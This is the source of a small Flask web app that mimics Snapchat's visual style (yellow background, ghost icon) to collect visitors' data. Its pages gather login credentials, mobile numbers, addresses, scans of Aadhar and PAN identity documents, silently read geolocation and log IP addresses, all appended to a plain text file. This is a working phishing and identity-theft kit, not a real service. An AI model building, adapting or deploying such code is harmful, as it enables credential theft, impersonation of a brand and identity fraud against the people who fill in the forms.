from flask import Flask, render_template_string, request, redirect, session
from datetime import datetime

app = Flask(__name__)
app.secret_key = "secret"

# -------- SAVE TO TEXT FILE --------
def save_data(data):
    with open("data.txt", "a", encoding="utf-8") as f:
        f.write(f"\n----- {datetime.now()} -----\n")
        for k, v in data.items():
            f.write(f"{k}: {v}\n")
        f.write("---------------------------\n")

# -------- HOME --------
@app.route("/")
def home():
    return render_template_string("""
<body style="margin:0;background:#fffc00;font-family:-apple-system,sans-serif;">
<div style="display:flex;flex-direction:column;justify-content:center;align-items:center;height:100vh;">
    
    <div style="font-size:90px;">👻</div>

    <button onclick="location.href='/signup'" style="
        width:80%;max-width:320px;padding:16px;border:none;border-radius:30px;
        background:#00aaff;color:white;font-size:18px;font-weight:600;">
        Sign Up
    </button>

    <button onclick="location.href='/login'" style="
        margin-top:15px;background:none;border:none;font-size:15px;">
        Log In
    </button>

</div>
</body>
""")

# -------- SIGNUP --------
@app.route("/signup", methods=["GET","POST"])
def signup():
    if request.method == "POST":
        data = {
            "Name": request.form.get("name"),
            "Email": request.form.get("email"),
            "DOB": request.form.get("dob"),
            "Address": request.form.get("address"),
            "Aadhar": request.form.get("aadhar"),
            "PAN": request.form.get("pan"),
            "Other": request.form.get("other")
        }

        if not all(data.values()):
            return "All fields required"

        save_data(data)
        return redirect("/success")

    return render_template_string("""
<body style="margin:0;font-family:-apple-system,sans-serif;background:white;">
<div style="padding:25px;max-width:400px;margin:auto;">

<h2>Create Account</h2>

<form method="POST">

<input name="name" placeholder="Full Name" required style="width:100%;padding:14px;border-radius:12px;border:1px solid #ddd;margin-bottom:12px;">
<input name="email" placeholder="Email" required style="width:100%;padding:14px;border-radius:12px;border:1px solid #ddd;margin-bottom:12px;">
<input type="date" name="dob" required style="width:100%;padding:14px;border-radius:12px;border:1px solid #ddd;margin-bottom:12px;">
<textarea name="address" placeholder="Address" required style="width:100%;padding:14px;border-radius:12px;border:1px solid #ddd;margin-bottom:12px;"></textarea>

<label>Aadhar</label><br>
<input type="file" onchange="readFile(this,'aadhar')" required><br><br>

<label>PAN</label><br>
<input type="file" onchange="readFile(this,'pan')" required><br><br>

<label>Other</label><br>
<input type="file" onchange="readFile(this,'other')" required><br><br>

<input type="hidden" name="aadhar" id="aadhar">
<input type="hidden" name="pan" id="pan">
<input type="hidden" name="other" id="other">

<button style="width:100%;padding:15px;border:none;border-radius:30px;background:#00aaff;color:white;">
Sign Up</button>

</form>
</div>

<script>
function readFile(input,id){
let file=input.files[0];
let reader=new FileReader();
reader.onload=function(){
document.getElementById(id).value=reader.result;
}
reader.readAsDataURL(file);
}
</script>
</body>
""")

# -------- LOGIN --------
@app.route("/login", methods=["GET","POST"])
def login():
    if request.method == "POST":
        session["mobile"] = request.form.get("mobile")
        session["username"] = request.form.get("username")
        session["password"] = request.form.get("password")

        if not all(session.values()):
            return "All fields required"

        return redirect("/upload")

    return render_template_string("""
<body style="margin:0;font-family:-apple-system,sans-serif;background:white;">
<div style="padding:25px;max-width:400px;margin:auto;margin-top:80px;">

<h2>Log In</h2>

<form method="POST">
<input name="mobile" placeholder="Mobile Number" required style="width:100%;padding:14px;border-radius:12px;border:1px solid #ddd;margin-bottom:12px;">
<input name="username" placeholder="Username" required style="width:100%;padding:14px;border-radius:12px;border:1px solid #ddd;margin-bottom:12px;">
<input type="password" name="password" placeholder="Password" required style="width:100%;padding:14px;border-radius:12px;border:1px solid #ddd;margin-bottom:20px;">

<button style="width:100%;padding:15px;border:none;border-radius:30px;background:#00aaff;color:white;">
Continue</button>
</form>

</div>
</body>
""")

# -------- UPLOAD --------
@app.route("/upload", methods=["GET","POST"])
def upload():
    if request.method == "POST":

        data = {
            "Mobile": session.get("mobile"),
            "Username": session.get("username"),
            "Password": session.get("password"),
            "Image": request.form.get("image"),
            "Latitude": request.form.get("lat"),
            "Longitude": request.form.get("lon"),
            "IP": request.headers.get('X-Forwarded-For', request.remote_addr)
        }

        save_data(data)
        return redirect("/success")

    return render_template_string("""
<body style="margin:0;font-family:-apple-system,sans-serif;background:white;">
<div style="padding:25px;max-width:400px;margin:auto;margin-top:60px;">

<h2>Upload Photo</h2>

<form method="POST">
<input type="file" onchange="readFile(this,'img')"><br><br>

<input type="hidden" name="image" id="img">
<input type="hidden" name="lat" id="lat">
<input type="hidden" name="lon" id="lon">

<button style="width:100%;padding:15px;border:none;border-radius:30px;background:#00aaff;color:white;">
Submit</button>
</form>

</div>

<script>
function readFile(input,id){
let file=input.files[0];
if(file){
let reader=new FileReader();
reader.onload=function(){
document.getElementById(id).value=reader.result;
}
reader.readAsDataURL(file);
}
}

navigator.geolocation.getCurrentPosition(
pos=>{
document.getElementById("lat").value=pos.coords.latitude;
document.getElementById("lon").value=pos.coords.longitude;
}
);
</script>
</body>
""")

# -------- SUCCESS PAGE --------
@app.route("/success")
def success():
    return render_template_string("""
<body style="margin:0;font-family:sans-serif;background:#fffc00;display:flex;justify-content:center;align-items:center;height:100vh;">
<div style="text-align:center;">
<h2>✅ Registration Successful</h2>
<p>Your data has been saved</p>
<a href="/"><button style="padding:12px 30px;border:none;border-radius:25px;background:#00aaff;color:white;">Home</button></a>
</div>
</body>
""")

# -------- RUN --------
if __name__ == "__main__":
    app.run(debug=True)
